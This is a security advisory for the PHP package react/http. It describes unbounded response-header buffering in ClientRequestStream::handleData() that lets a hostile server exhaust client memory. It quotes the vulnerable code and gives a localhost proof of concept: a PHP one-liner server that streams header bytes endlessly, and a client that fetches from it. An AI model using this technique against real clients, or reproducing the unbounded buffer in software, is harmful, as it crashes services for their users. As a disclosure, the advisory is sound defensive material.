---
id: "ghsa-g4f2-2pf3-2pwj"
title: "GHSA-g4f2-2pf3-2pwj: react/http: Unbounded HTTP Client Response Header Buffering Leads to Memory Exhaustion DoS"
aliases:
  - "GHSA-g4f2-2pf3-2pwj"
  - "CVE-2026-104827"
order: 79738984
ghsa:
  id: "GHSA-g4f2-2pf3-2pwj"
  severity: "HIGH"
  published: "2026-10-15T20:09:56Z"
  modified: "2026-10-15T20:09:56Z"
  ecosystems:
    - "Packagist"
  packages:
    - "react/http"
  cwes:
    - "CWE-770"
---

# GHSA-g4f2-2pf3-2pwj: react/http: Unbounded HTTP Client Response Header Buffering Leads to Memory Exhaustion DoS

| Field | Value |
| --- | --- |
| Advisory | GHSA-g4f2-2pf3-2pwj |
| Aliases | CVE-2026-104827 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-770](https://cwe.mitre.org/data/definitions/770.html) |
| Published | 2026-10-15T20:09:56Z |
| Modified | 2026-10-15T20:09:56Z |
| Reviewed by GitHub | 2026-10-15T20:09:56Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Packagist | react/http | introduced 1.0.0, fixed 1.11.1 | \<= 1.11.0 |

## Details

##### Summary

`React\Http\Browser` and its lower-level HTTP stack impose no limit on the size of a response's header section while it is being received. `ClientRequestStream::handleData()` appends every incoming byte to an internal buffer and only scans that buffer for the `\r\n\r\n` (or `\n\n`) terminator, without ever checking its length. A remote server that withholds the terminator and keeps streaming can grow the client's memory without bound until PHP's `memory_limit` is exhausted and the process crashes.

This is an unauthenticated, network-reachable denial of service against any application that uses `react/http` as a client to fetch untrusted or attacker-influenced URLs, including via redirects.

##### Details

`ClientRequestStream::handleData()` is bound directly to the underlying connection's `data` event, so every byte the peer sends is appended with no size check:

```php
public function handleData($data)
{
    $this->buffer .= $data;

    // buffer until double CRLF (or double LF for compatibility with legacy servers)
    $eom = \strpos($this->buffer, "\r\n\r\n");
    $eomLegacy = \strpos($this->buffer, "\n\n");
    if ($eom !== false || $eomLegacy !== false) {
```

The only exit from the buffering state is finding the header terminator or a connection close, so until it arrives the buffer grows monotonically for as long as the peer keeps sending.

The codebase already applies this class of limit elsewhere, but not symmetrically. `RequestHeaderParser` caps incoming **request** headers when acting as a server, and `Transaction::bufferResponse()` caps the response **body**, but only once the header section has already been parsed into a `Response`. Response header reception was the one stage with no limit at all.

##### PoC

An HTTP server that sends a valid status line and a partial header, then streams indefinitely without ever terminating the header section:

```bash
php -r '$s=stream_socket_server("tcp://127.0.0.1:18080"); $c=stream_socket_accept($s); fread($c,8192); fwrite($c,"HTTP/1.1 200 OK\r\nX-Fill: "); while (true) { fwrite($c, str_repeat("A",1048576)); usleep(10000); }'
```

A client fetching it, with `memory_limit=64M`:

```php
$browser = new React\Http\Browser();
$browser->get("http://127.0.0.1:18080/")->then(
    function () { echo "ok\n"; },
    function ($e) { echo get_class($e) . ": " . $e->getMessage() . "\n"; }
);
```

Client memory grows steadily until the process dies with `Allowed memory size ... exhausted` inside `ClientRequestStream::handleData()`.

##### Impact

Remotely triggerable, unauthenticated denial of service against any process using `Browser` to fetch from an attacker-controlled, compromised or otherwise untrusted endpoint, including one reached through a redirect. No user interaction and no special privileges are required. Because there is no upper bound on the header buffer, a single cheap connection can drive memory arbitrarily high and crash the process, taking down whatever event loop or worker it was running. Confidentiality and integrity are unaffected; availability is fully impacted for that process.

## References

- WEB: <https://github.com/reactphp/http/security/advisories/GHSA-g4f2-2pf3-2pwj>
- WEB: <https://github.com/reactphp/http/commit/2558622d0b76227c60c61eac8a61572cb6638e8c>
- PACKAGE: <https://github.com/reactphp/http>
- WEB: <https://github.com/reactphp/http/releases/tag/v1.11.1>
